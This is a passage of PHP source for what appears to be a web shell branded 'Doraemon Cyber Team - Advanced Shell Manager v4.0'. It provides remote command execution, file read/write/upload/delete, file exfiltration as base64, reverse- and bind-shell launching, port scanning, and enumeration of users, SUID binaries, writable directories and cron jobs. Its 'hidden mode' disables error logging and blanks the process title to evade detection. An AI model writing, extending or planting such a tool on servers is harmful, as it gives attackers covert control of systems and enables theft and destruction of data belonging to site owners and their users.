    switch ($algorithm) {
        case 'md5':
            return md5($text);
        case 'sha1':
            return sha1($text);
        case 'sha256':
            return hash('sha256', $text);
        case 'sha512':
            return hash('sha512', $text);
        default:
            return "Unsupported algorithm";
    }
}

// Function to encode/decode text
function encodeDecode($text, $action) {
    switch ($action) {
        case 'base64_encode':
            return base64_encode($text);
        case 'base64_decode':
            return base64_decode($text);
        case 'url_encode':
            return urlencode($text);
        case 'url_decode':
            return urldecode($text);
        case 'html_encode':
            return htmlspecialchars($text);
        case 'html_decode':
            return htmlspecialchars_decode($text);
        default:
            return "Unsupported action";
    }
}

// Handle API requests (AJAX)
if (isset($_POST['api_request']) && validateCSRFToken($_POST['csrf_token'])) {
    header('Content-Type: application/json');
    
    $response = ['success' => false, 'message' => '', 'data' => null];
    
    try {
        switch ($_POST['api_request']) {
            case 'file_list':
                $dir = $_POST['dir'] ?? getcwd();
                $dir = str_replace('\\', '/', $dir);
                $dir = rtrim($dir, '/');
                
                if (!is_dir($dir)) {
                    $dir = getcwd();
                }
                
                $files = [];
                $dirs = [];
                
                if ($handle = opendir($dir)) {
                    while (false !== ($entry = readdir($handle))) {
                        if ($entry != "." && $entry != "..") {
                            $full_path = $dir . '/' . $entry;
                            if (is_dir($full_path)) {
                                $dirs[] = [
                                    'name' => $entry,
                                    'path' => $full_path,
                                    'perms' => substr(sprintf('%o', fileperms($full_path)), -4),
                                    'modified' => date('Y-m-d H:i:s', filemtime($full_path))
                                ];
                            } else {
                                $files[] = [
                                    'name' => $entry,
                                    'path' => $full_path,
                                    'size' => filesize($full_path),
                                    'perms' => substr(sprintf('%o', fileperms($full_path)), -4),
                                    'modified' => date('Y-m-d H:i:s', filemtime($full_path))
                                ];
                            }
                        }
                    }
                    closedir($handle);
                }
                
                sort($dirs);
                sort($files);
                
                $response['success'] = true;
                $response['data'] = [
                    'current_dir' => $dir,
                    'dirs' => $dirs,
                    'files' => $files
                ];
                break;
                
            case 'execute_command':
                $command = $_POST['command'] ?? '';
                $method = $_POST['method'] ?? 'auto';
                
                if (empty($command)) {
                    throw new Exception("Command cannot be empty");
                }
                
                $result = executeCommand($command, $method);
                
                $response['success'] = true;
                $response['data'] = $result;
                break;
                
            case 'file_content':
                $file = $_POST['file'] ?? '';
                
                if (empty($file) || !is_file($file)) {
                    throw new Exception("File not found or not accessible");
                }
                
                $content = file_get_contents($file);
                
                $response['success'] = true;
                $response['data'] = $content;
                break;
                
            case 'save_file':
                $file = $_POST['file'] ?? '';
                $content = $_POST['content'] ?? '';
                
                if (empty($file)) {
                    throw new Exception("File path cannot be empty");
                }
                
                if (file_put_contents($file, $content) === false) {
                    throw new Exception("Failed to save file");
                }
                
                $response['success'] = true;
                $response['message'] = "File saved successfully";
                break;
                
            case 'upload_file':
                if (!isset($_FILES['file'])) {
                    throw new Exception("No file uploaded");
                }
                
                $target = $current_dir . '/' . basename($_FILES['file']['name']);
                
                if (move_uploaded_file($_FILES['file']['tmp_name'], $target)) {
                    $response['success'] = true;
                    $response['message'] = "File uploaded successfully";
                } else {
                    throw new Exception("Failed to upload file");
                }
                break;
                
            case 'delete_file':
                $file = $_POST['file'] ?? '';
                
                if (empty($file)) {
                    throw new Exception("File path cannot be empty");
                }
                
                if (is_file($file)) {
                    if (unlink($file)) {
                        $response['success'] = true;
                        $response['message'] = "File deleted successfully";
                    } else {
                        throw new Exception("Failed to delete file");
                    }
                } elseif (is_dir($file)) {
                    $iterator = new RecursiveIteratorIterator(
                        new RecursiveDirectoryIterator($file, RecursiveDirectoryIterator::SKIP_DOTS),
                        RecursiveIteratorIterator::CHILD_FIRST
                    );
                    foreach ($iterator as $item) {
                        if ($item->isDir()) {
                            rmdir($item->getPathname());
                        } else {
                            unlink($item->getPathname());
                        }
                    }
                    if (rmdir($file)) {
                        $response['success'] = true;
                        $response['message'] = "Directory deleted successfully";
                    } else {
                        throw new Exception("Failed to delete directory");
                    }
                } else {
                    throw new Exception("File or directory not found");
                }
                break;
                
            case 'create_directory':
                $dirname = $_POST['dirname'] ?? '';
                
                if (empty($dirname)) {
                    throw new Exception("Directory name cannot be empty");
                }
                
                $target = $current_dir . '/' . $dirname;
                
                if (mkdir($target, 0755, true)) {
                    $response['success'] = true;
                    $response['message'] = "Directory created successfully";
                } else {
                    throw new Exception("Failed to create directory");
                }
                break;
                
            case 'create_file':
                $filename = $_POST['filename'] ?? '';
                
                if (empty($filename)) {
                    throw new Exception("File name cannot be empty");
                }
                
                $target = $current_dir . '/' . $filename;
                
                if (touch($target)) {
                    $response['success'] = true;
                    $response['message'] = "File created successfully";
                } else {
                    throw new Exception("Failed to create file");
                }
                break;
                
            case 'rename':
                $oldname = $_POST['oldname'] ?? '';
                $newname = $_POST['newname'] ?? '';
                
                if (empty($oldname) || empty($newname)) {
                    throw new Exception("File names cannot be empty");
                }
                
                $oldpath = $current_dir . '/' . $oldname;
                $newpath = $current_dir . '/' . $newname;
                
                if (rename($oldpath, $newpath)) {
                    $response['success'] = true;
                    $response['message'] = "File renamed successfully";
                } else {
                    throw new Exception("Failed to rename file");
                }
                break;
                
            case 'chmod':
                $file = $_POST['file'] ?? '';
                $perm = $_POST['perm'] ?? '';
                
                if (empty($file) || empty($perm)) {
                    throw new Exception("File path and permissions cannot be empty");
                }
                
                $target = $current_dir . '/' . $file;
                
                if (chmod($target, octdec($perm))) {
                    $response['success'] = true;
                    $response['message'] = "Permissions changed successfully";
                } else {
                    throw new Exception("Failed to change permissions");
                }
                break;
                
            case 'server_info':
                $disabled_functions = getDisabledFunctions();
                $available_methods = [];
                $all_methods = ['shell_exec', 'passthru', 'system', 'exec', 'popen', 'proc_open', 'com', 'pcntl', 'expect'];
                
                foreach ($all_methods as $method) {
                    if (function_exists($method) && !in_array($method, $disabled_functions)) {
                        $available_methods[] = $method;
                    }
                }
                
                $server_info = [
                    'OS' => php_uname(),
                    'PHP Version' => phpversion(),
                    'Server Software' => $_SERVER['SERVER_SOFTWARE'] ?? 'Unknown',
                    'Document Root' => $_SERVER['DOCUMENT_ROOT'] ?? 'Unknown',
                    'User' => get_current_user(),
                    'Safe Mode' => ini_get('safe_mode') ? 'On' : 'Off',
                    'Open Basedir' => ini_get('open_basedir') ?: 'None',
                    'Disabled Functions' => implode(', ', $disabled_functions) ?: 'None',
                    'Available Methods' => implode(', ', $available_methods) ?: 'None',
                    'Disk Space Total' => is_readable($current_dir) ? round(disk_total_space($current_dir) / (1024*1024*1024), 2) . ' GB' : 'N/A',
                    'Disk Space Free' => is_readable($current_dir) ? round(disk_free_space($current_dir) / (1024*1024*1024), 2) . ' GB' : 'N/A',
                ];
                
                $response['success'] = true;
                $response['data'] = $server_info;
                break;
                
            case 'reverse_shell':
                if (!isset($_SESSION['shell_auth'])) {
                    throw new Exception("Shell authentication required");
                }
                
                $ip = $_POST['ip'] ?? '';
                $port = $_POST['port'] ?? '';
                $type = $_POST['type'] ?? 'bash';
                
                if (empty($ip) || empty($port)) {
                    throw new Exception("IP and port cannot be empty");
                }
                
                $shell = createReverseShell($ip, $port, $type);
                $result = executeCommand($shell);
                
                $response['success'] = true;
                $response['data'] = $result;
                break;
                
            case 'bind_shell':
                if (!isset($_SESSION['shell_auth'])) {
                    throw new Exception("Shell authentication required");
                }
                
                $port = $_POST['port'] ?? '';
                $type = $_POST['type'] ?? 'bash';
                
                if (empty($port)) {
                    throw new Exception("Port cannot be empty");
                }
                
                $shell = createBindShell($port, $type);
                $result = executeCommand($shell);
                
                $response['success'] = true;
                $response['data'] = $result;
                break;
                
            case 'port_scan':
                if (!isset($_SESSION['shell_auth'])) {
                    throw new Exception("Shell authentication required");
                }
                
                $target = $_POST['target'] ?? '';
                $ports = $_POST['ports'] ?? '';
                
                if (empty($target) || empty($ports)) {
                    throw new Exception("Target and ports cannot be empty");
                }
                
                $result = scanPorts($target, $ports);
                
                $response['success'] = true;
                $response['data'] = $result;
                break;
                
            case 'enumerate':
                if (!isset($_SESSION['shell_auth'])) {
                    throw new Exception("Shell authentication required");
                }
                
                $type = $_POST['enum_type'] ?? '';
                
                switch ($type) {
                    case 'users':
                        $result = enumerateUsers();
                        break;
                    case 'network':
                        $result = enumerateNetwork();
                        break;
                    case 'processes':
                        $result = enumerateProcesses();
                        break;
                    case 'services':
                        $result = enumerateServices();
                        break;
                    case 'suid':
                        $result = findSUIDFiles();
                        break;
                    case 'writable':
                        $result = findWritableDirs();
                        break;
                    case 'cron':
                        $result = checkCronJobs();
                        break;
                    default:
                        throw new Exception("Invalid enumeration type");
                }
                
                $response['success'] = true;
                $response['data'] = $result;
                break;
                
            case 'hash':
                if (!isset($_SESSION['shell_auth'])) {
                    throw new Exception("Shell authentication required");
                }
                
                $text = $_POST['text'] ?? '';
                $algorithm = $_POST['algorithm'] ?? 'md5';
                
                if (empty($text)) {
                    throw new Exception("Text cannot be empty");
                }
                
                $result = generateHash($text, $algorithm);
                
                $response['success'] = true;
                $response['data'] = $result;
                break;
                
            case 'encode_decode':
                if (!isset($_SESSION['shell_auth'])) {
                    throw new Exception("Shell authentication required");
                }
                
                $text = $_POST['text'] ?? '';
                $action = $_POST['action'] ?? '';
                
                if (empty($text) || empty($action)) {
                    throw new Exception("Text and action cannot be empty");
                }
                
                $result = encodeDecode($text, $action);
                
                $response['success'] = true;
                $response['data'] = $result;
                break;
                
            case 'download':
                $file = $_POST['file'] ?? '';
                
                if (empty($file) || !is_file($file)) {
                    throw new Exception("File not found or not accessible");
                }
                
                $response['success'] = true;
                $response['data'] = [
                    'name' => basename($file),
                    'size' => filesize($file),
                    'content' => base64_encode(file_get_contents($file))
                ];
                break;
                
            default:
                throw new Exception("Invalid API request");
        }
    } catch (Exception $e) {
        $response['message'] = $e->getMessage();
    }
    
    echo json_encode($response);
    exit;
}

// Get disabled functions
 $disabled_functions = getDisabledFunctions();

// Get available command execution methods
 $available_methods = [];
 $all_methods = ['shell_exec', 'passthru', 'system', 'exec', 'popen', 'proc_open', 'com', 'pcntl', 'expect'];
foreach ($all_methods as $method) {
    if (function_exists($method) && !in_array($method, $disabled_functions)) {
        $available_methods[] = $method;
    }
}

// Get server info
 $server_info = [
    'OS' => php_uname(),
    'PHP Version' => phpversion(),
    'Server Software' => $_SERVER['SERVER_SOFTWARE'] ?? 'Unknown',
    'Document Root' => $_SERVER['DOCUMENT_ROOT'] ?? 'Unknown',
    'User' => get_current_user(),
    'Safe Mode' => ini_get('safe_mode') ? 'On' : 'Off',
    'Open Basedir' => ini_get('open_basedir') ?: 'None',
    'Disabled Functions' => implode(', ', $disabled_functions) ?: 'None',
    'Disk Space Total' => is_readable($current_dir) ? round(disk_total_space($current_dir) / (1024*1024*1024), 2) . ' GB' : 'N/A',
    'Disk Space Free' => is_readable($current_dir) ? round(disk_free_space($current_dir) / (1024*1024*1024), 2) . ' GB' : 'N/A',
];

// Get mode-specific checks
 $hidden_mode_checks = [];
 $aggressive_mode_checks = [];

if ($current_mode === 'hidden') {
    // Checks for stealth
    $hidden_mode_checks['Disable Error Reporting'] = ini_set('display_errors', 0);
    $hidden_mode_checks['Disable Error Logging'] = ini_set('log_errors', 0);
    $hidden_mode_checks['Set Time Limit'] = set_time_limit(0);
    $hidden_mode_checks['Memory Limit'] = ini_set('memory_limit', '256M');
    $hidden_mode_checks['Hide Process'] = function_exists('cli_set_process_title') ? cli_set_process_title(' ') : 'N/A';
}

if ($current_mode === 'aggressive') {
    // Checks for power
    $aggressive_mode_checks['Allow URL fopen'] = ini_get('allow_url_fopen') ? 'Yes' : 'No';
    $aggressive_mode_checks['Allow URL include'] = ini_get('allow_url_include') ? 'Yes' : 'No';
    $aggressive_mode_checks['Open Basedir'] = ini_get('open_basedir') ? 'Set' : 'Not Set';
    $aggressive_mode_checks['Disabled Functions Count'] = count($disabled_functions);
    $aggressive_mode_checks['Available Execution Methods'] = count($available_methods);
    $aggressive_mode_checks['Curl Support'] = function_exists('curl_init') ? 'Yes' : 'No';
    $aggressive_mode_checks['OpenSSL Support'] = extension_loaded('openssl') ? 'Yes' : 'No';
}
?>
<!DOCTYPE html>
<html>
<head>
    <title>Doraemon Cyber Team - Advanced Shell Manager v4.0</title>
    <meta charset="utf-8">
    <meta name="viewport" content="width=device-width, initial-scale=1">
    <style>
        * {
            margin: 0;
            padding: 0;
            box-sizing: border-box;
        }
        body {
            font-family: 'Courier New', monospace;
            background: #000;
            color: #00ff00;
            line-height: 1.6;
        }
        .container {
            max-width: 1400px;
            margin: 0 auto;
            padding: 20px;
        }
        header {
            background: rgba(0, 0, 0, 0.8);
            padding: 20px;
            border-bottom: 2px solid #00ff00;
            margin-bottom: 20px;
            display: flex;
            justify-content: space-between;
            align-items: center;
        }
        .logo {
            display: flex;
            align-items: center;
            gap: 15px;
        }
        .logo h1 {
            font-size: 24px;
            color: #00ff00;
            text-shadow: 0 0 10px #00ff00;
        }
        .mode-indicator {
            padding: 5px 15px;
            border-radius: 20px;
            font-weight: bold;
        }
        .mode-hidden {
            background: rgba(255, 0, 0, 0.3);
            border: 1px solid #ff0000;
            color: #ff0000;
        }
        .mode-middle {
            background: rgba(255, 255, 0, 0.3);
            border: 1px solid #ffff00;
            color: #ffff00;
        }
        .mode-aggressive {
            background: rgba(0, 255, 0, 0.3);
            border: 1px solid #00ff00;
            color: #00ff00;
        }
        .nav {
            display: flex;
            gap: 10px;
            margin-bottom: 20px;
            flex-wrap: wrap;
        }
        .nav a {
            padding: 8px 15px;
            background: rgba(0, 255, 0, 0.1);
            border: 1px solid #00ff00;
            color: #00ff00;
            text-decoration: none;
            border-radius: 5px;
            transition: all 0.3s;
            white-space: nowrap;
            cursor: pointer;
        }
        .nav a:hover {
            background: rgba(0, 255, 0, 0.3);
            box-shadow: 0 0 10px rgba(0, 255, 0, 0.5);
        }
        .nav a.active {
            background: rgba(0, 255, 0, 0.3);
        }
        .main-content {
            display: grid;
            grid-template-columns: 1fr 1fr;
            gap: 20px;
        }
        .panel {
            background: rgba(0, 0, 0, 0.8);
            border: 1px solid #00ff00;
            border-radius: 5px;
            padding: 20px;
            box-shadow: 0 0 15px rgba(0, 255, 0, 0.2);
        }
        .panel-header {
            display: flex;
            justify-content: space-between;
            align-items: center;
            margin-bottom: 15px;
            padding-bottom: 10px;
            border-bottom: 1px solid #00ff00;
        }
        .panel-title {
            font-size: 18px;
            font-weight: bold;
        }
        .breadcrumb {
            margin-bottom: 15px;
            padding: 10px;
            background: rgba(0, 0, 0, 0.5);
            border-radius: 5px;
            word-break: break-all;
            overflow-wrap: break-word;
        }
        .breadcrumb a {
            color: #00ff00;
            text-decoration: none;
            cursor: pointer;
        }
        .breadcrumb a:hover {
            text-decoration: underline;
        }
        .file-list {
            width: 100%;
            border-collapse: collapse;
        }
        .file-list th, .file-list td {
            padding: 8px;
            text-align: left;
            border-bottom: 1px solid rgba(0, 255, 0, 0.2);
        }
        .file-list th {
            background: rgba(0, 255, 0, 0.1);
        }
        .file-list tr:hover {
            background: rgba(0, 255, 0, 0.1);
        }
        .file-actions {
            display: flex;
            gap: 5px;
            flex-wrap: wrap;
        }
        .file-actions a {
            padding: 3px 8px;
            background: rgba(0, 255, 0, 0.1);
            border: 1px solid #00ff00;
            color: #00ff00;
            text-decoration: none;
            border-radius: 3px;
            font-size: 12px;
            white-space: nowrap;
            cursor: pointer;
        }
        .file-actions a:hover {
            background: rgba(0, 255, 0, 0.3);
        }
        .form-group {
            margin-bottom: 15px;
        }
        .form-group label {
            display: block;
            margin-bottom: 5px;
        }
        .form-control {
            width: 100%;
            padding: 8px;
            background: rgba(0, 0, 0, 0.5);
            border: 1px solid #00ff00;
            color: #00ff00;
            border-radius: 3px;
        }
        .btn {
            padding: 8px 15px;
            background: rgba(0, 255, 0, 0.2);
            border: 1px solid #00ff00;
            color: #00ff00;
            cursor: pointer;
            border-radius: 3px;
            transition: all 0.3s;
            white-space: nowrap;
        }
        .btn:hover {
            background: rgba(0, 255, 0, 0.4);
            box-shadow: 0 0 10px rgba(0, 255, 0, 0.5);
        }
        .btn-danger {
            background: rgba(255, 0, 0, 0.2);
            border: 1px solid #ff0000;
            color: #ff0000;
        }
        .btn-danger:hover {
            background: rgba(255, 0, 0, 0.4);
            box-shadow: 0 0 10px rgba(255, 0, 0, 0.5);
        }
        .command-result {
            background: rgba(0, 0, 0, 0.7);
            padding: 15px;
            border-radius: 5px;
            margin-top: 15px;
            white-space: pre-wrap;
            font-family: 'Courier New', monospace;
            max-height: 300px;
            overflow-y: auto;
        }
        .server-info {
            display: grid;
            grid-template-columns: 1fr 1fr;
            gap: 10px;
        }
        .info-item {
            padding: 8px;
            background: rgba(0, 0, 0, 0.5);
            border-radius: 3px;
        }
        .info-label {
            font-weight: bold;
            color: #ffff00;
        }
        .hidden-mode-notice {
            background: rgba(255, 0, 0, 0.1);
            border: 1px solid #ff0000;
            padding: 15px;
            border-radius: 5px;
            margin-bottom: 20px;
            text-align: center;
        }
        .editor {
            width: 100%;
            min-height: 400px;
            background: rgba(0, 0, 0, 0.7);
            border: 1px solid #00ff00;
            color: #00ff00;
            padding: 10px;
            font-family: 'Courier New', monospace;
            border-radius: 3px;
        }
        .mode-selector {
            display: flex;
            gap: 10px;
            margin-bottom: 15px;
            flex-wrap: wrap;
        }
        .mode-btn {
            flex: 1;
            padding: 10px;
            background: rgba(0, 0, 0, 0.5);
            border: 1px solid #00ff00;
            color: #00ff00;
            cursor: pointer;
            border-radius: 3px;
            transition: all 0.3s;
            text-align: center;
        }
        .mode-btn:hover {
            background: rgba(0, 255, 0, 0.2);
        }
        .mode-btn.active {
            background: rgba(0, 255, 0, 0.3);
            box-shadow: 0 0 10px rgba(0, 255, 0, 0.5);
        }
        .footer {
            text-align: center;
            padding: 20px;
            margin-top: 20px;
            border-top: 1px solid #00ff00;
        }
        .shell-auth {
            background: rgba(255, 0, 0, 0.1);
            border: 1px solid #ff0000;
            padding: 15px;
            border-radius: 5px;
            margin-bottom: 20px;
        }
        .tabs {
            display: flex;
            gap: 10px;
            margin-bottom: 15px;
            border-bottom: 1px solid #00ff00;
        }
        .tab {
            padding: 8px 15px;
            background: rgba(0, 0, 0, 0.5);
            border: 1px solid #00ff00;
            border-bottom: none;
            color: #00ff00;
            cursor: pointer;
            border-radius: 5px 5px 0 0;
        }
        .tab.active {
            background: rgba(0, 255, 0, 0.2);
        }
        .tab-content {
            display: none;
        }
        .tab-content.active {
            display: block;
        }
        .loading {
            display: inline-block;
            width: 20px;
            height: 20px;
            border: 3px solid rgba(0, 255, 0, 0.3);
            border-radius: 50%;
            border-top-color: #00ff00;
            animation: spin 1s ease-in-out infinite;
        }
        @keyframes spin {
            to { transform: rotate(360deg); }
        }
        .notification {
            position: fixed;
            top: 20px;
            right: 20px;
            padding: 15px;
            border-radius: 5px;
            color: #fff;
            font-weight: bold;
            z-index: 1000;
            max-width: 300px;
            box-shadow: 0 0 10px rgba(0, 0, 0, 0.5);
        }
        .notification.success {
            background: rgba(0, 128, 0, 0.8);
            border: 1px solid #008000;
        }
        .notification.error {
            background: rgba(128, 0, 0, 0.8);
            border: 1px solid #800000;
        }
        .modal {
            display: none;
            position: fixed;
            z-index: 1000;
            left: 0;
            top: 0;
            width: 100%;
            height: 100%;
            overflow: auto;
            background-color: rgba(0, 0, 0, 0.8);
        }
        .modal-content {
            background-color: rgba(0, 0, 0, 0.9);
            margin: 10% auto;
            padding: 20px;
            border: 1px solid #00ff00;
            border-radius: 5px;
            width: 80%;
            max-width: 600px;
        }
        .close {
            color: #ff0000;
            float: right;
            font-size: 28px;
            font-weight: bold;
            cursor: pointer;
        }
        .close:hover {
            color: #fff;
        }
        @media (max-width: 768px) {
            .main-content {
                grid-template-columns: 1fr;
            }
            .server-info {
                grid-template-columns: 1fr;
            }
            .nav {
                flex-direction: column;
            }
            .nav a {
                width: 100%;
            }
        }
    </style>
</head>
<body>
    <div class="container">
        <header>
            <div class="logo">
                <h1>🐱 DORAEMON CYBER TEAM 🐱</h1>
                <span>Advanced Shell Manager v4.0</span>
            </div>
            <div class="mode-indicator mode-<?php echo $current_mode; ?>">
                Mode: <?php echo ucfirst($current_mode); ?>
            </div>
        </header>

        <div class="nav">
            <a id="nav-file-manager" class="active" onclick="showView('file-manager')">File Manager</a>
            <a id="nav-server-info" onclick="showView('server-info')">Server Info</a>
            <a id="nav-php-info" onclick="showView('php-info')">PHP Functions</a>
            <a id="nav-terminal" onclick="showView('terminal')">Terminal</a>
            <a id="nav-upload" onclick="showView('upload')">Upload</a>
            <a id="nav-tools" onclick="showView('tools')">Tools</a>
            <a id="nav-shells" onclick="showView('shells')">Shells</a>
            <a id="nav-enum" onclick="showView('enum')">Enumeration</a>
            <a id="nav-crypto" onclick="showView('crypto')">Crypto</a>
            <a href="?logout=1">Logout</a>
        </div>

        <?php if ($current_mode === 'hidden'): ?>
        <div class="hidden-mode-notice">
            <strong>Hidden Mode Active:</strong> Operating in stealth. Error reporting is disabled. Process title hidden. Use navigation carefully.
            <br>
            <strong>Stealth Checks:</strong>
            <?php foreach ($hidden_mode_checks as $check => $result): ?>
                <?php echo "$check: " . ($result ? 'Enabled' : 'Disabled') . "; "; ?>
            <?php endforeach; ?>
        </div>
        <?php endif; ?>

        <div class="mode-selector">
            <form method="post" style="display: flex; width: 100%;">
                <input type="hidden" name="csrf_token" value="<?php echo $csrf_token; ?>">
                <input type="hidden" name="change_mode" value="1">
                <button type="submit" name="mode" value="hidden" class="mode-btn <?php echo $current_mode === 'hidden' ? 'active' : ''; ?>">
                    Hidden Mode
                </button>
                <button type="submit" name="mode" value="middle" class="mode-btn <?php echo $current_mode === 'middle' ? 'active' : ''; ?>">
                    Middle Mode
                </button>
                <button type="submit" name="mode" value="aggressive" class="mode-btn <?php echo $current_mode === 'aggressive' ? 'active' : ''; ?>">
                    Aggressive Mode
                </button>
            </form>
        </div>

        <?php if (!isset($_SESSION['shell_auth'])): ?>
        <div class="shell-auth">
            <form method="post" id="shell-auth-form">
                <input type="hidden" name="csrf_token" value="<?php echo $csrf_token; ?>">
                <div class="form-group">
                    <label>Shell Password (for advanced features):</label>
                    <input type="password" name="shell_password" class="form-control" placeholder="Enter shell password" required>
                </div>
                <button type="submit" class="btn">Authenticate</button>
                <?php if (isset($shell_error)) echo "<div class='error'>$shell_error</div>"; ?>
            </form>
        </div>
        <?php endif; ?>

        <!-- File Manager View -->
        <div id="file-manager-view" class="view-content">
            <div class="main-content">
                <div class="panel">
                    <div class="panel-header">
                        <div class="panel-title">File Manager</div>
                        <div id="current-dir">Current Directory: <?php echo $current_dir; ?></div>
                    </div>
                    <div class="breadcrumb" id="breadcrumb">
                        <!-- Breadcrumb will be populated by JavaScript -->
                    </div>
                    <table class="file-list" id="file-list">
                        <thead>
                            <tr>
                                <th>Name</th>
                                <th>Size</th>
                                <th>Permissions</th>
                                <th>Modified</th>
                                <th>Actions</th>
                            </tr>
                        </thead>
                        <tbody id="file-list-body">
                            <!-- File list will be populated by JavaScript -->
                        </tbody>
                    </table>
                </div>
                <div class="panel">
                    <div class="panel-header">
                        <div class="panel-title">Quick Actions</div>
                    </div>
                    <div id="quick-actions-content">
                        <!-- Quick actions will be populated by JavaScript -->
                    </div>
                </div>
            </div>
        </div>

        <!-- Server Info View -->
        <div id="server-info-view" class="view-content" style="display: none;">
            <div class="panel">
                <div class="panel-header">
                    <div class="panel-title">Server Information</div>
                </div>
                <div class="server-info" id="server-info-content">
                    <!-- Server info will be populated by JavaScript -->
                </div>
                <?php if ($current_mode === 'aggressive'): ?>
                <div class="panel-header">
                    <div class="panel-title">Aggressive Mode Checks</div>
                </div>
                <div class="server-info">
                    <?php foreach ($aggressive_mode_checks as $check => $result): ?>
                    <div class="info-item">
                        <span class="info-label"><?php echo $check; ?>:</span> <?php echo $result; ?>
                    </div>
                    <?php endforeach; ?>
                </div>
                <?php endif; ?>
            </div>
        </div>

        <!-- PHP Info View -->
        <div id="php-info-view" class="view-content" style="display: none;">
            <div class="panel">
                <div class="panel-header">
                    <div class="panel-title">PHP Functions Status</div>
                </div>
                <div class="form-group">
                    <label>Disabled Functions:</label>
                    <div class="command-result"><?php echo empty($disabled_functions) ? 'None' : implode(', ', $disabled_functions); ?></div>
                </div>
                <div class="form-group">
                    <label>Available Command Execution Methods:</label>
                    <div class="command-result"><?php echo empty($available_methods) ? 'None' : implode(', ', $available_methods); ?></div>
                </div>
            </div>
        </div>

        <!-- Terminal View -->
        <div id="terminal-view" class="view-content" style="display: none;">
            <div class="panel">
                <div class="panel-header">
                    <div class="panel-title">Terminal</div>
                </div>
                <form id="terminal-form">
                    <input type="hidden" name="csrf_token" value="<?php echo $csrf_token; ?>">
                    <input type="hidden" name="api_request" value="execute_command">
                    <div class="form-group">
                        <label>Command:</label>
                        <input type="text" name="command" class="form-control" placeholder="Enter command..." required>
                    </div>
                    <div class="form-group">
                        <label>Execution Method:</label>
                        <select name="method" class="form-control">
                            <option value="auto">Auto Select</option>
                            <?php foreach ($available_methods as $method): ?>
                            <option value="<?php echo $method; ?>"><?php echo $method; ?></option>
                            <?php endforeach; ?>
                        </select>
                    </div>
                    <button type="submit" class="btn">Execute</button>
                </form>
                <div id="terminal-result" class="command-result" style="display: none;"></div>
            </div>
        </div>

        <!-- Upload View -->
        <div id="upload-view" class="view-content" style="display: none;">
            <div class="panel">
                <div class="panel-header">
                    <div class="panel-title">File Upload</div>
                </div>
                <form id="upload-form" enctype="multipart/form-data">
                    <input type="hidden" name="csrf_token" value="<?php echo $csrf_token; ?>">
                    <input type="hidden" name="api_request" value="upload_file">
                    <div class="form-group">
                        <label>Select File:</label>
                        <input type="file" name="file" class="form-control" required>
                    </div>
                    <button type="submit" class="btn">Upload</button>
                </form>
                <div id="upload-result" class="command-result" style="display: none;"></div>
            </div>
        </div>

        <!-- Tools View -->
        <div id="tools-view" class="view-content" style="display: none;">
            <div class="panel">
                <div class="panel-header">
                    <div class="panel-title">Tools</div>
                </div>
                <div class="tabs">
                    <div class="tab active" onclick="showTab('mkdir')">Create Directory</div>
                    <div class="tab" onclick="showTab('touch')">Create File</div>
                    <div class="tab" onclick="showTab('create-executable')">Create Executable</div>
                </div>
                <div id="mkdir" class="tab-content active">
                    <form id="mkdir-form">
                        <input type="hidden" name="csrf_token" value="<?php echo $csrf_token; ?>">
                        <input type="hidden" name="api_request" value="create_directory">
                        <div class="form-group">
                            <label>Directory Name:</label>
                            <input type="text" name="dirname" class="form-control" placeholder="Directory name" required>
                        </div>
                        <button type="submit" class="btn">Create</button>
                    </form>
                    <div id="mkdir-result" class="command-result" style="display: none;"></div>
                </div>
                <div id="touch" class="tab-content">
                    <form id="touch-form">
                        <input type="hidden" name="csrf_token" value="<?php echo $csrf_token; ?>">
                        <input type="hidden" name="api_request" value="create_file">
                        <div class="form-group">
                            <label>File Name:</label>
                            <input type="text" name="filename" class="form-control" placeholder="File name" required>
                        </div>
                        <button type="submit" class="btn">Create</button>
                    </form>
                    <div id="touch-result" class="command-result" style="display: none;"></div>
                </div>
                <div id="create-executable" class="tab-content">
                    <form id="create-executable-form">
                        <input type="hidden" name="csrf_token" value="<?php echo $csrf_token; ?>">
                        <input type="hidden" name="api_request" value="save_file">
                        <div class="form-group">
                            <label>Script Name:</label>
                            <input type="text" name="file" class="form-control" placeholder="Script name (e.g., script.php)" required>
                        </div>
                        <div class="form-group">
                            <label>Script Content:</label>
                            <textarea name="content" class="form-control" rows="10" placeholder="Script content..."></textarea>
                        </div>
                        <button type="submit" class="btn">Create & Make Executable</button>
                    </form>
                    <div id="create-executable-result" class="command-result" style="display: none;"></div>
                </div>
            </div>
        </div>

        <!-- Shells View -->
        <div id="shells-view" class="view-content" style="display: none;">
            <?php if (isset($_SESSION['shell_auth'])): ?>
            <div class="panel">
                <div class="panel-header">
                    <div class="panel-title">Shell Management</div>
                </div>
                <div class="tabs">
                    <div class="tab active" onclick="showTab('reverse-shell')">Reverse Shell</div>
                    <div class="tab" onclick="showTab('bind-shell')">Bind Shell</div>
                    <div class="tab" onclick="showTab('port-scan')">Port Scanner</div>
                </div>
                <div id="reverse-shell" class="tab-content active">
                    <form id="reverse-shell-form">
                        <input type="hidden" name="csrf_token" value="<?php echo $csrf_token; ?>">
                        <input type="hidden" name="api_request" value="reverse_shell">
                        <div class="form-group">
                            <label>IP Address:</label>
                            <input type="text" name="ip" class="form-control" placeholder="Your IP address" required>
                        </div>
                        <div class="form-group">
                            <label>Port:</label>
                            <input type="text" name="port" class="form-control" placeholder="Port number" required>
                        </div>
                        <div class="form-group">
                            <label>Shell Type:</label>
                            <select name="type" class="form-control">
                                <option value="bash">Bash</option>
                                <option value="perl">Perl</option>
                                <option value="python">Python</option>
                                <option value="php">PHP</option>
                                <option value="ruby">Ruby</option>
                                <option value="nc">Netcat</option>
                                <option value="java">Java</option>
                                <option value="powershell">PowerShell</option>
                            </select>
                        </div>
                        <button type="submit" class="btn">Generate Reverse Shell</button>
                    </form>
                    <div id="reverse-shell-result" class="command-result" style="display: none;"></div>
                </div>
                <div id="bind-shell" class="tab-content">
                    <form id="bind-shell-form">
                        <input type="hidden" name="csrf_token" value="<?php echo $csrf_token; ?>">
                        <input type="hidden" name="api_request" value="bind_shell">
                        <div class="form-group">
                            <label>Port:</label>
                            <input type="text" name="port" class="form-control" placeholder="Port number" required>
                        </div>
                        <div class="form-group">
                            <label>Shell Type:</label>
                            <select name="type" class="form-control">
                                <option value="bash">Bash</option>
                                <option value="nc">Netcat</option>
                                <option value="socat">Socat</option>
                            </select>
                        </div>
                        <button type="submit" class="btn">Generate Bind Shell</button>
                    </form>
                    <div id="bind-shell-result" class="command-result" style="display: none;"></div>
                </div>
                <div id="port-scan" class="tab-content">
                    <form id="port-scan-form">
                        <input type="hidden" name="csrf_token" value="<?php echo $csrf_token; ?>">
